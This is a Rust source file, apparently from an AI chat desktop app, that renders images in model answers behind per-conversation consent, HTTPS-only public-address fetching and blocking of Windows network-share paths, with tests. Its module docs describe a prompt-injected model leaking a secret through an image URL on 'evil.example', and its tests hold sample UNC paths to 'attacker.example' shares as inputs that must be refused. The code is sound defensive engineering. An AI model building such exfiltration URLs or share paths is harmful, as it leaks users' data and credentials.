//! Images in answers: local files, and web images once the user allows
//! them for the conversation.
//!
//! Each conversation, each workspace's chat, has an `Images` of its own:
//! whether its web images load, the hosts waiting for its consent bar, and
//! its working folder (ADR 0016: a workspace owns its conversation). The
//! loaders are the window's, so a web image loads only once a conversation
//! that allowed web images has shown it.
//!
//! - Before an answer is drawn, `prepare` rewrites its images. A local
//!   path is resolved against the conversation's working folder and gets
//!   an "open in Preview" link after it. On Windows, a path on a network
//!   share is never read (`on_this_machine`). A web image is drawn only once the
//!   user allowed web images for this conversation; until then it's a link
//!   with its alt text, and its host is listed for the consent bar.
//! - `BytesLoader` reads `file://` URIs and fetches `https://` ones. It
//!   fetches only while web images are allowed, only over HTTPS, never
//!   from this machine or its networks (checked on every address the host
//!   resolves to, so redirects and DNS rebinding are covered too), with a
//!   size cap and a timeout.
//! - `ImageLoader` decodes PNG, JPEG, GIF (the first frame) and WebP with
//!   the `image` crate, in Rust, under size limits. Nothing is shown to the
//!   model: these images are only drawn.
//!
//! A model that read a prompt injection can put data into an image URL
//! (`https://evil.example/x.png?d=<secret>`), and loading the image sends
//! it. That's why web images wait for the user, and why the consent bar
//! names the hosts and says which URLs carry a query.

use std::{
    collections::{BTreeMap, HashMap},
    io::Cursor,
    net::IpAddr,
    path::{Path, PathBuf},
    sync::{Arc, Mutex, OnceLock},
    time::Duration,
};

use eframe::egui::{
    self, ColorImage, Context,
    load::{
        Bytes, BytesLoadResult, BytesLoader as EguiBytesLoader, BytesPoll, ImageLoadResult,
        ImageLoader as EguiImageLoader, ImagePoll, LoadError, SizeHint,
    },
};

/// The largest local file read as an image.
const MAX_FILE: u64 = 32 << 20;
/// The largest web image downloaded.
const MAX_DOWNLOAD: u64 = 10 << 20;
/// How long a web image may take, redirects included.
const FETCH_TIMEOUT: Duration = Duration::from_secs(15);
/// Larger than this either way isn't decoded (and wouldn't fit a texture).
const MAX_SIDE: u32 = 8192;
/// What a decoder may allocate.
const MAX_ALLOC: u64 = 256 << 20;
/// The scheme of the link that opens a local image in the Preview stack.
pub const OPEN_SCHEME: &str = "tai-image:";

/// Whether web images load in this conversation.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum Web {
    /// Not asked yet.
    #[default]
    Ask,
    Allowed,
    Denied,
}

/// One conversation's images: see the module docs.
#[derive(Default)]
pub struct Images {
    web: Web,
    /// The web images seen while `web` is `Ask`: host → whether any of its
    /// URLs carries a query.
    hosts: BTreeMap<String, bool>,
    /// The conversation's working folder, for relative paths.
    workdir: Option<PathBuf>,
}

impl Images {
    /// The user answered the consent bar.
    pub fn set_web(&mut self, ctx: &Context, web: Web) {
        self.web = web;
        self.hosts.clear();
        ctx.request_repaint();
    }

    /// A new conversation asks again.
    pub fn new_conversation(&mut self) {
        self.web = Web::Ask;
        self.hosts.clear();
    }

    /// The hosts waiting for the consent bar, and whether each one's URLs
    /// carry a query.
    pub fn pending_hosts(&self) -> Vec<(String, bool)> {
        if self.web != Web::Ask {
            return Vec::new();
        }
        self.hosts.iter().map(|(h, q)| (h.clone(), *q)).collect()
    }

    pub fn set_workdir(&mut self, dir: Option<&str>) {
        self.workdir = dir.map(PathBuf::from);
    }

    /// Open `path` in the Preview stack, resolved as an answer's path is.
    pub fn request_open(&self, path: &str) {
        let resolved = resolve(path, self.workdir.as_deref());
        lock().open.push(resolved);
    }

    /// `text` with its images made ready to draw (see the module docs).
    /// Answers without images come back as they are.
    pub fn prepare<'a>(&mut self, text: &'a str) -> std::borrow::Cow<'a, str> {
        if !text.contains("![") {
            return text.into();
        }
        let mut hosts = Vec::new();
        let mut allowed = Vec::new();
        let out = rewrite(
            text,
            self.web,
            self.workdir.as_deref(),
            &mut hosts,
            &mut allowed,
        );
        if self.web == Web::Ask {
            for (host, query) in hosts {
                *self.hosts.entry(host).or_default() |= query;
            }
        }
        if !allowed.is_empty() {
            lock().allowed.extend(allowed);
        }
        out.into()
    }
}

/// What the window's loaders share: images to open in the Preview stack,
/// and the web images a conversation that allowed them has shown.
#[derive(Default)]
struct Shared {
    open: Vec<PathBuf>,
    allowed: std::collections::HashSet<String>,
}

fn lock() -> std::sync::MutexGuard<'static, Shared> {
    static SHARED: OnceLock<Mutex<Shared>> = OnceLock::new();
    SHARED
        .get_or_init(Mutex::default)
        .lock()
        .unwrap_or_else(|e| e.into_inner())
}

pub fn take_open() -> Vec<PathBuf> {
    std::mem::take(&mut lock().open)
}

/// Install the loaders on `ctx`.
pub fn install(ctx: &Context) {
    ctx.add_bytes_loader(Arc::new(BytesLoader::default()));
    ctx.add_image_loader(Arc::new(ImageLoader::default()));
}

// --- rewriting answers ------------------------------------------------------

fn rewrite(
    text: &str,
    web: Web,
    workdir: Option<&Path>,
    hosts: &mut Vec<(String, bool)>,
    allowed: &mut Vec<String>,
) -> String {
    use pulldown_cmark::{Event, Parser, Tag, TagEnd};
    let mut out = String::with_capacity(text.len() + 64);
    let mut copied = 0;
    let mut links = 0usize;
    let mut image: Option<(std::ops::Range<usize>, String, String)> = None;
    for (event, range) in Parser::new_ext(text, crate::chat::markdown_options()).into_offset_iter()
    {
        match event {
            Event::Start(Tag::Link { .. }) => links += 1,
            Event::End(TagEnd::Link) => links = links.saturating_sub(1),
            Event::Start(Tag::Image { dest_url, .. }) if image.is_none() => {
                image = Some((range, dest_url.to_string(), String::new()));
            }
            Event::Text(t) | Event::Code(t) => {
                if let Some((_, _, alt)) = &mut image {
                    alt.push_str(&t);
                }
            }
            Event::End(TagEnd::Image) => {
                let Some((range, dest, alt)) = image.take() else {
                    continue;
                };
                if range.start < copied {
                    continue;
                }
                out.push_str(&text[copied..range.start]);
                out.push_str(&replacement(
                    &dest,
                    &alt,
                    links > 0,
                    web,
                    workdir,
                    hosts,
                    allowed,
                ));
                copied = range.end;
            }
            _ => {}
        }
    }
    out.push_str(&text[copied..]);
    out
}

/// What an image `![alt](dest)` becomes.
fn replacement(
    dest: &str,
    alt: &str,
    in_link: bool,
    web: Web,
    workdir: Option<&Path>,
    hosts: &mut Vec<(String, bool)>,
    allowed: &mut Vec<String>,
) -> String {
    let label = if alt.trim().is_empty() {
        "image".to_string()
    } else {
        format!("image: {}", escape(alt.trim()))
    };
    let lower = dest.to_ascii_lowercase();
    if lower.starts_with("https://") || lower.starts_with("http://") {
        let parsed = url::Url::parse(dest).ok();
        // One that would never load (plain HTTP, this machine, a private
        // network) isn't offered on the consent bar either.
        if let Some(url) = parsed.as_ref().filter(|u| web_url_allowed(u).is_ok()) {
            if web == Web::Allowed {
                allowed.push(source_uri(dest).to_string());
                return format!("![{}](<{dest}>)", escape(alt));
            }
            if web == Web::Ask
                && let Some(host) = url.host_str()
            {
                hosts.push((host.to_string(), url.query().is_some()));
            }
        }
        // A link can't hold a link, so inside one the image is just text.
        return if in_link || dest.contains(['<', '>', '\n']) {
            format!("*{label}*")
        } else {
            format!("[{label}](<{dest}>)")
        };
    }
    if lower.starts_with("data:") || (dest.contains("://") && !lower.starts_with("file://")) {
        return format!("*{label}*");
    }
    let path = resolve(dest.strip_prefix("file://").unwrap_or(dest), workdir);
    let shown = path.to_string_lossy();
    if shown.contains(['<', '>', '\n']) || !on_this_machine(&path) {
        return format!("*{label}*");
    }
    let uri = file_uri(&path);
    if in_link {
        format!("![{}](<{uri}>)", escape(alt))
    } else {
        format!(
            "![{}](<{uri}>) [open in Preview](<{OPEN_SCHEME}{shown}>)",
            escape(alt)
        )
    }
}

/// `path` as an answer means it: `~` is the home folder, and a relative
/// path is inside the working folder.
fn resolve(path: &str, workdir: Option<&Path>) -> PathBuf {
    let home = || std::env::var_os("HOME").or_else(|| std::env::var_os("USERPROFILE"));
    let path = match path.strip_prefix("~/").or_else(|| path.strip_prefix("~\\")) {
        Some(rest) => match home() {
            Some(home) => PathBuf::from(home).join(rest),
            None => PathBuf::from(path),
        },
        None => PathBuf::from(path),
    };
    match workdir {
        Some(dir) if path.is_relative() => dir.join(path),
        _ => path,
    }
}

/// Whether reading `path` stays on this machine. On Windows, reading a
/// path that names a network share (`\\host\share`, `//host/share`,
/// `\\?\UNC\…`) connects to that host over SMB and offers it the user's
/// NTLM credentials, and an answer's image path is model output. So only
/// drive paths are read there, and anything else is refused: a relative
/// path under a working folder on a share too.
fn on_this_machine(path: &Path) -> bool {
    #[cfg(windows)]
    {
        use std::path::{Component, Prefix};
        // `\??\UNC\host\share` goes to the NT object manager as it is, a
        // share, though Rust parses it as a rooted path.
        let text = path.as_os_str().to_string_lossy();
        if text.starts_with(r"\??\") || text.starts_with("/??/") {
            return false;
        }
        // A path without a drive takes it from the current folder, which
        // may be on a share, so decide on the full path. `absolute` only
        // parses (GetFullPathNameW); it doesn't touch the file.
        let Ok(full) = std::path::absolute(path) else {
            return false;
        };
        matches!(
            full.components().next(),
            Some(Component::Prefix(p)) if matches!(p.kind(), Prefix::Disk(_) | Prefix::VerbatimDisk(_))
        )
    }
    #[cfg(not(windows))]
    {
        let _ = path;
        true
    }
}

/// The URI the loaders take for a local path. It isn't percent-encoded:
/// only these loaders read it back.
fn file_uri(path: &Path) -> String {
    let p = path.to_string_lossy().replace('\\', "/");
    if p.starts_with('/') {
        format!("file://{p}")
    } else {
        format!("file:///{p}")
    }
}

/// The path in a URI from `file_uri`.
fn uri_path(uri: &str) -> Option<PathBuf> {
    let rest = uri.strip_prefix("file://")?;
    // file:///C:/x on Windows.
    let rest = match rest.as_bytes() {
        [b'/', _, b':', ..] if cfg!(windows) => &rest[1..],
        _ => rest,
    };
    Some(PathBuf::from(rest))
}

/// The URI without the frame egui adds to a GIF or WebP one: its Image
/// asks for `{uri}#{frame}` (egui 0.36.2, widgets/image.rs,
/// `encode_animated_image_uri`), as egui_extras' loaders expect. These
/// loaders draw the first frame, and egui asks only for frame 0 without
/// the frame timings they don't store.
fn source_uri(uri: &str) -> &str {
    match egui::decode_animated_image_uri(uri) {
        Ok((base, _)) if is_animated(base) => base,
        _ => uri,
    }
}

fn is_animated(uri: &str) -> bool {
    let lower = uri.to_ascii_lowercase();
    lower.ends_with(".gif") || lower.ends_with(".webp")
}

/// Markdown that shows the image at `path` (absolute, from the
/// `display_file` tool), or `None` when it isn't an image tai-gui decodes.
pub fn shown_markdown(path: &str) -> Option<String> {
    let lower = path.to_ascii_lowercase();
    let image = [".png", ".jpg", ".jpeg", ".gif", ".webp"]
        .iter()
        .any(|ext| lower.ends_with(ext));
    if !image || path.contains(['<', '>', '\n']) {
        return None;
    }
    let name = Path::new(path)
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    Some(format!("\n\n![{}](<{path}>)\n", escape(&name)))
}

fn escape(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        if "\\`*_[](){}<>#+-!|".contains(c) {
            out.push('\\');
        }
        out.push(c);
    }
    out
}

// --- web URLs ---------------------------------------------------------------

/// Whether a web image may be fetched from `url`, before any DNS lookup.
fn web_url_allowed(url: &url::Url) -> Result<(), String> {
    if url.scheme() != "https" {
        return Err("only HTTPS images load".into());
    }
    if !url.username().is_empty() || url.password().is_some() {
        return Err("a URL with a user name or password doesn't load".into());
    }
    match url.host() {
        Some(url::Host::Domain(d)) => {
            let d = d.trim_end_matches('.').to_ascii_lowercase();
            if d == "localhost" || d.ends_with(".localhost") || d.ends_with(".local") {
                return Err(format!("{d} is this machine or its network"));
            }
            Ok(())
        }
        Some(url::Host::Ipv4(ip)) => public(IpAddr::V4(ip)),
        Some(url::Host::Ipv6(ip)) => public(IpAddr::V6(ip)),
        None => Err("no host".into()),
    }
}

/// Whether `ip` is on the public internet, not this machine or a private,
/// link-local, shared or reserved network.
fn public(ip: IpAddr) -> Result<(), String> {
    let local = match ip {
        IpAddr::V4(v4) => {
            let [a, b, ..] = v4.octets();
            v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_unspecified()
                || v4.is_broadcast()
                || v4.is_multicast()
                || v4.is_documentation()
                || a == 0
                || (a == 100 && (64..128).contains(&b)) // shared, RFC 6598
                || (a == 198 && (b == 18 || b == 19)) // benchmarking
                || a >= 240
        }
        IpAddr::V6(v6) => {
            if let Some(v4) = v6.to_ipv4_mapped() {
                return public(IpAddr::V4(v4));
            }
            let first = v6.segments()[0];
            v6.is_loopback()
                || v6.is_unspecified()
                || v6.is_multicast()
                || (first & 0xfe00) == 0xfc00 // unique local
                || (first & 0xffc0) == 0xfe80 // link-local
                || first == 0x2001 && v6.segments()[1] == 0x0db8 // documentation
        }
    };
    if local {
        Err(format!("{ip} is this machine or a private network"))
    } else {
        Ok(())
    }
}

/// ureq's resolver, refusing a host that resolves to a local address. With
/// a proxy, the proxy resolves the image's host and this resolves only the
/// proxy, which may well be on a private network, so it's let through.
#[derive(Debug, Default)]
struct PublicOnly(ureq::unversioned::resolver::DefaultResolver);

impl ureq::unversioned::resolver::Resolver for PublicOnly {
    fn resolve(
        &self,
        uri: &ureq::http::Uri,
        config: &ureq::config::Config,
        timeout: ureq::unversioned::transport::NextTimeout,
    ) -> Result<ureq::unversioned::resolver::ResolvedSocketAddrs, ureq::Error> {
        let addrs = self.0.resolve(uri, config, timeout)?;
        if config.proxy().is_none()
            && let Some(Err(why)) = addrs.iter().map(|a| public(a.ip())).find(Result::is_err)
        {
            return Err(ureq::Error::Io(std::io::Error::new(
                std::io::ErrorKind::PermissionDenied,
                why,
            )));
        }
        Ok(addrs)
    }
}

fn agent() -> &'static ureq::Agent {
    static AGENT: OnceLock<ureq::Agent> = OnceLock::new();
    AGENT.get_or_init(|| {
        let config = ureq::Agent::config_builder()
            .https_only(true)
            .timeout_global(Some(FETCH_TIMEOUT))
            .max_redirects(5)
            .user_agent("tai")
            .tls_config(
                ureq::tls::TlsConfig::builder()
                    .root_certs(ureq::tls::RootCerts::PlatformVerifier)
                    .build(),
            )
            .build();
        ureq::Agent::with_parts(
            config,
            ureq::unversioned::transport::DefaultConnector::new(),
            PublicOnly::default(),
        )
    })
}

fn fetch(uri: &str) -> Result<Vec<u8>, String> {
    let url = url::Url::parse(uri).map_err(|e| e.to_string())?;
    web_url_allowed(&url)?;
    let mut response = agent()
        .get(uri)
        .header("Accept", "image/png,image/jpeg,image/gif,image/webp")
        .call()
        .map_err(|e| e.to_string())?;
    let kind = response
        .headers()
        .get("content-type")
        .and_then(|v| v.to_str().ok())
        .unwrap_or_default()
        .to_ascii_lowercase();
    if !kind.starts_with("image/") {
        return Err(format!("not an image ({kind})"));
    }
    response
        .body_mut()
        .with_config()
        .limit(MAX_DOWNLOAD)
        .read_to_vec()
        .map_err(|e| e.to_string())
}

fn read_file(path: &Path) -> Result<Vec<u8>, String> {
    // Checked here too: the Preview stack's links lead here without
    // `replacement`.
    if !on_this_machine(path) {
        return Err("not on this machine".into());
    }
    let meta = std::fs::metadata(path).map_err(|e| e.to_string())?;
    if !meta.is_file() {
        return Err("not a file".into());
    }
    if meta.len() > MAX_FILE {
        return Err(format!("larger than {} MB", MAX_FILE >> 20));
    }
    std::fs::read(path).map_err(|e| e.to_string())
}

// --- loaders ----------------------------------------------------------------

#[derive(Clone)]
enum Slot<T> {
    Pending,
    Ready(T),
    Failed(String),
}

type Cache<T> = Arc<Mutex<HashMap<String, Slot<T>>>>;

fn get<T: Clone>(cache: &Cache<T>, uri: &str) -> Option<Slot<T>> {
    cache
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .get(uri)
        .cloned()
}

fn put<T>(cache: &Cache<T>, uri: &str, slot: Slot<T>) {
    cache
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .insert(uri.to_string(), slot);
}

/// Reads `file://` and fetches `https://`, off the UI thread.
#[derive(Default)]
struct BytesLoader {
    cache: Cache<Arc<[u8]>>,
}

impl EguiBytesLoader for BytesLoader {
    fn id(&self) -> &str {
        "tai::answer_images::BytesLoader"
    }

    fn load(&self, ctx: &Context, uri: &str) -> BytesLoadResult {
        let uri = source_uri(uri);
        let web = uri.starts_with("https://") || uri.starts_with("http://");
        let path = uri_path(uri);
        if !web && path.is_none() {
            return Err(LoadError::NotSupported);
        }
        match get(&self.cache, uri) {
            Some(Slot::Ready(bytes)) => {
                return Ok(BytesPoll::Ready {
                    size: None,
                    bytes: Bytes::Shared(bytes),
                    mime: None,
                });
            }
            Some(Slot::Pending) => return Ok(BytesPoll::Pending { size: None }),
            Some(Slot::Failed(why)) => return Err(LoadError::Loading(why)),
            None => {}
        }
        if web && !lock().allowed.contains(uri) {
            return Err(LoadError::Loading(
                "web images aren't allowed in this conversation".into(),
            ));
        }
        put(&self.cache, uri, Slot::Pending);
        let (cache, ctx, uri) = (Arc::clone(&self.cache), ctx.clone(), uri.to_string());
        std::thread::Builder::new()
            .name("tai-image-load".into())
            .spawn(move || {
                let got = match &path {
                    Some(path) => read_file(path),
                    None => fetch(&uri),
                };
                let slot = match got {
                    Ok(bytes) => Slot::Ready(bytes.into()),
                    Err(why) => {
                        tracing::warn!("image {uri}: {why}");
                        Slot::Failed(why)
                    }
                };
                put(&cache, &uri, slot);
                ctx.request_repaint();
            })
            .map_err(|e| LoadError::Loading(e.to_string()))?;
        Ok(BytesPoll::Pending { size: None })
    }

    fn forget(&self, uri: &str) {
        self.cache
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(uri);
    }

    fn forget_all(&self) {
        self.cache.lock().unwrap_or_else(|e| e.into_inner()).clear();
    }

    fn byte_size(&self) -> usize {
        self.cache
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .values()
            .map(|s| match s {
                Slot::Ready(b) => b.len(),
                _ => 0,
            })
            .sum()
    }

    fn has_pending(&self) -> bool {
        self.cache
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .values()
            .any(|s| matches!(s, Slot::Pending))
    }
}

/// Decodes what `BytesLoader` got, off the UI thread.
#[derive(Default)]
struct ImageLoader {
    cache: Cache<Arc<ColorImage>>,
}

impl EguiImageLoader for ImageLoader {
    fn id(&self) -> &str {
        "tai::answer_images::ImageLoader"
    }

    fn load(&self, ctx: &Context, uri: &str, _size_hint: SizeHint) -> ImageLoadResult {
        let uri = source_uri(uri);
        if !(uri.starts_with("file://")
            || uri.starts_with("https://")
            || uri.starts_with("http://"))
        {
            return Err(LoadError::NotSupported);
        }
        match get(&self.cache, uri) {
            Some(Slot::Ready(image)) => return Ok(ImagePoll::Ready { image }),
            Some(Slot::Pending) => return Ok(ImagePoll::Pending { size: None }),
            Some(Slot::Failed(why)) => return Err(LoadError::Loading(why)),
            None => {}
        }
        let bytes = match ctx.try_load_bytes(uri)? {
            BytesPoll::Ready { bytes, .. } => bytes,
            BytesPoll::Pending { size } => return Ok(ImagePoll::Pending { size }),
        };
        put(&self.cache, uri, Slot::Pending);
        let (cache, ctx, uri) = (Arc::clone(&self.cache), ctx.clone(), uri.to_string());
        let bytes: Arc<[u8]> = match bytes {
            Bytes::Static(b) => b.into(),
            Bytes::Shared(b) => b,
        };
        std::thread::Builder::new()
            .name("tai-image-decode".into())
            .spawn(move || {
                let slot = match decode(&bytes) {
                    Ok(image) => Slot::Ready(Arc::new(image)),
                    Err(why) => {
                        tracing::warn!("image {uri}: {why}");
                        Slot::Failed(why)
                    }
                };
                put(&cache, &uri, slot);
                ctx.request_repaint();
            })
            .map_err(|e| LoadError::Loading(e.to_string()))?;
        Ok(ImagePoll::Pending { size: None })
    }

    fn forget(&self, uri: &str) {
        self.cache
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(uri);
    }

    fn forget_all(&self) {
        self.cache.lock().unwrap_or_else(|e| e.into_inner()).clear();
    }

    fn byte_size(&self) -> usize {
        self.cache
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .values()
            .map(|s| match s {
                Slot::Ready(i) => i.pixels.len() * 4,
                _ => 0,
            })
            .sum()
    }

    fn has_pending(&self) -> bool {
        self.cache
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .values()
            .any(|s| matches!(s, Slot::Pending))
    }
}

/// Decode PNG, JPEG, GIF or WebP, whichever the bytes are, under limits.
fn decode(bytes: &[u8]) -> Result<ColorImage, String> {
    let mut reader = image::ImageReader::new(Cursor::new(bytes))
        .with_guessed_format()
        .map_err(|e| e.to_string())?;
    let mut limits = image::Limits::default();
    limits.max_image_width = Some(MAX_SIDE);
    limits.max_image_height = Some(MAX_SIDE);
    limits.max_alloc = Some(MAX_ALLOC);
    reader.limits(limits);
    let image = reader.decode().map_err(|e| e.to_string())?.to_rgba8();
    let size = [image.width() as usize, image.height() as usize];
    Ok(ColorImage::from_rgba_unmultiplied(size, image.as_raw()))
}

/// An image in the Preview stack: the file, fitted to the pane.
pub fn show_file(ui: &mut egui::Ui, path: &Path) {
    let shown = path.to_string_lossy();
    // A cut-off label shows the whole text on hover by itself.
    ui.add(egui::Label::new(egui::RichText::new(shown.as_ref()).weak()).truncate());
    egui::ScrollArea::both()
        .auto_shrink([false, false])
        .show(ui, |ui| {
            ui.add(
                egui::Image::from_uri(file_uri(path))
                    .max_size(ui.available_size())
                    .fit_to_original_size(1.0)
                    .show_loading_spinner(true),
            );
        });
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(text: &str, web: Web) -> (String, Vec<(String, bool)>) {
        let mut hosts = Vec::new();
        let out = rewrite(
            text,
            web,
            Some(Path::new("/work")),
            &mut hosts,
            &mut Vec::new(),
        );
        (out, hosts)
    }

    #[test]
    fn a_web_image_waits_for_the_user() {
        let (out, hosts) = run(
            "See ![a cat](https://img.example/c.png?x=1) here.",
            Web::Ask,
        );
        assert_eq!(
            out,
            "See [image: a cat](<https://img.example/c.png?x=1>) here."
        );
        assert_eq!(hosts, vec![("img.example".to_string(), true)]);
        let (out, hosts) = run("![a cat](https://img.example/c.png)", Web::Denied);
        assert_eq!(out, "[image: a cat](<https://img.example/c.png>)");
        assert!(hosts.is_empty());
        let (out, _) = run("![a cat](https://img.example/c.png)", Web::Allowed);
        assert_eq!(out, "![a cat](<https://img.example/c.png>)");
    }

    #[test]
    fn allowed_still_refuses_local_and_plain_http() {
        for url in [
            "http://img.example/c.png",
            "https://127.0.0.1/c.png",
            "https://10.1.2.3/c.png",
            "https://[::1]/c.png",
            "https://localhost:8080/c.png",
            "https://user:pw@img.example/c.png",
        ] {
            let (out, _) = run(&format!("![x]({url})"), Web::Allowed);
            assert!(out.starts_with("[image: x]"), "{url}: {out}");
            let (_, hosts) = run(&format!("![x]({url})"), Web::Ask);
            assert!(hosts.is_empty(), "{url} is offered: {hosts:?}");
        }
    }

    #[test]
    fn a_badge_inside_a_link_stays_text() {
        let (out, _) = run(
            "[![build](https://ci.example/b.svg)](https://ci.example)",
            Web::Ask,
        );
        assert_eq!(out, "[*image: build*](https://ci.example)");
    }

    #[test]
    fn a_local_path_is_in_the_working_folder_and_opens_in_preview() {
        let (out, hosts) = run("![plot](out/plot.png)", Web::Ask);
        // The Preview link holds the path as the platform joins it.
        let shown = Path::new("/work").join("out/plot.png");
        assert_eq!(
            out,
            format!(
                "![plot](<file:///work/out/plot.png>) [open in Preview](<tai-image:{}>)",
                shown.display()
            )
        );
        assert!(hosts.is_empty());
        // A path with a space is written in <…>, or it isn't an image.
        let (out, _) = run("![](</tmp/a b.png>)", Web::Ask);
        assert!(out.contains("<file:///tmp/a b.png>"), "{out}");
        let (out, _) = run("![x](data:image/png;base64,AAAA)", Web::Allowed);
        assert_eq!(out, "*image: x*");
    }

    #[cfg(windows)]
    #[test]
    fn a_network_path_is_never_read_on_windows() {
        // Markdown takes `\\` for one backslash, so an answer names
        // `\\host\share` as `\\\\host\\share`.
        for dest in [
            r"\\\\attacker.example\\share\\a.png",
            "//attacker.example/share/a.png",
            "<file:////attacker.example/share/a.png>",
            r"\\\\?\\UNC\\attacker.example\\share\\a.png",
            r"\\\\.\\pipe\\x.png",
            r"\\??\\UNC\\attacker.example\\share\\a.png",
            "/??/UNC/attacker.example/share/a.png",
        ] {
            let (out, _) = run(&format!("![x]({dest})"), Web::Allowed);
            assert_eq!(out, "*image: x*", "{dest}");
        }
        let share = Path::new(r"\\attacker.example\share\a.png");
        assert_eq!(read_file(share), Err("not on this machine".into()));
        assert_eq!(
            uri_path(&file_uri(share)).map(|p| read_file(&p)),
            Some(Err("not on this machine".into()))
        );
        let mut hosts = Vec::new();
        let under_share = rewrite(
            "![x](a.png)",
            Web::Allowed,
            Some(Path::new(r"\\attacker.example\share")),
            &mut hosts,
            &mut Vec::new(),
        );
        assert_eq!(under_share, "*image: x*");
        // Drive paths still are, and so is one rooted on the current drive.
        let (out, _) = run(r"![x](C:\work\a.png)", Web::Ask);
        assert!(out.starts_with("![x](<file:///C:/work/a.png>)"), "{out}");
        assert!(on_this_machine(Path::new(r"\work\a.png")));
        assert!(on_this_machine(Path::new(r"\\?\C:\work\a.png")));
    }

    /// Two workspaces' conversations: allowing web images in one neither
    /// shows them nor lets them load in the other (ADR 0016).
    #[test]
    fn each_conversation_has_its_own_consent() {
        let text = "![cat](https://img.example/only-a.png)";
        let (mut a, mut b) = (Images::default(), Images::default());
        let ctx = Context::default();
        a.set_web(&ctx, Web::Allowed);
        assert!(a.prepare(text).starts_with("![cat]"));
        assert!(lock().allowed.contains("https://img.example/only-a.png"));
        assert!(b.prepare(text).starts_with("[image: cat]"));
        assert_eq!(b.pending_hosts(), vec![("img.example".to_string(), false)]);
        assert!(a.pending_hosts().is_empty());
        a.set_workdir(Some("/a"));
        b.set_workdir(Some("/b"));
        assert!(a.prepare("![x](p.png)").contains("/a/p.png"));
        assert!(b.prepare("![x](p.png)").contains("/b/p.png"));
    }

    #[test]
    fn text_without_images_is_untouched() {
        let text = "Use `![x](y)` in code, or [a link](https://e.example).";
        assert_eq!(Images::default().prepare(text), text);
        let (out, _) = run("```\n![x](https://e.example/a.png)\n```", Web::Ask);
        assert_eq!(out, "```\n![x](https://e.example/a.png)\n```");
    }

    #[test]
    fn public_addresses_only() {
        for ip in [
            "127.0.0.1",
            "192.168.1.5",
            "169.254.169.254",
            "100.64.0.1",
            "::1",
            "fd00::1",
            "::ffff:10.0.0.1",
        ] {
            assert!(public(ip.parse().unwrap()).is_err(), "{ip}");
        }
        for ip in ["93.184.215.14", "2606:4700::6810:84e5"] {
            assert!(public(ip.parse().unwrap()).is_ok(), "{ip}");
        }
    }

    #[test]
    fn a_displayed_file_becomes_an_image_if_it_is_one() {
        assert_eq!(
            shown_markdown("/r/ppxai-original-preview.png").as_deref(),
            Some("\n\n![ppxai\\-original\\-preview.png](</r/ppxai-original-preview.png>)\n")
        );
        assert_eq!(shown_markdown("/r/notes.md"), None);
        assert_eq!(shown_markdown("/r/logo.svg"), None);
    }

    /// egui asks for a GIF or WebP as `{uri}#{frame}` (popos-tai's test).
    #[test]
    fn a_frame_suffix_is_dropped_for_gif_and_webp() {
        assert_eq!(source_uri("file:///a/pic.webp#0"), "file:///a/pic.webp");
        assert_eq!(
            source_uri("https://e.example/anim.GIF#3"),
            "https://e.example/anim.GIF"
        );
        assert_eq!(source_uri("file:///a/plot.png"), "file:///a/plot.png");
        assert_eq!(
            source_uri("https://e.example/a.png#0"),
            "https://e.example/a.png#0"
        );
    }

    #[test]
    fn gif_and_webp_decode() {
        let pixel = image::RgbaImage::from_pixel(2, 1, image::Rgba([9, 8, 7, 255]));
        for format in [image::ImageFormat::Gif, image::ImageFormat::WebP] {
            let mut bytes = Vec::new();
            image::DynamicImage::ImageRgba8(pixel.clone())
                .write_to(&mut Cursor::new(&mut bytes), format)
                .unwrap();
            assert_eq!(decode(&bytes).unwrap().size, [2, 1], "{format:?}");
        }
    }

    #[test]
    fn decoding_has_limits() {
        // A PNG header claiming 100000 x 100000 pixels.
        let mut png = Vec::new();
        png.extend_from_slice(b"\x89PNG\r\n\x1a\n\0\0\0\x0dIHDR");
        png.extend_from_slice(&100_000u32.to_be_bytes());
        png.extend_from_slice(&100_000u32.to_be_bytes());
        png.extend_from_slice(&[8, 6, 0, 0, 0, 0, 0, 0, 0]);
        assert!(decode(&png).is_err());
        assert!(decode(b"not an image").is_err());
        // A real 1x1 PNG decodes.
        let mut ok = Vec::new();
        image::RgbaImage::from_pixel(1, 1, image::Rgba([1, 2, 3, 255]))
            .write_to(&mut Cursor::new(&mut ok), image::ImageFormat::Png)
            .unwrap();
        assert_eq!(decode(&ok).unwrap().size, [1, 1]);
    }
}
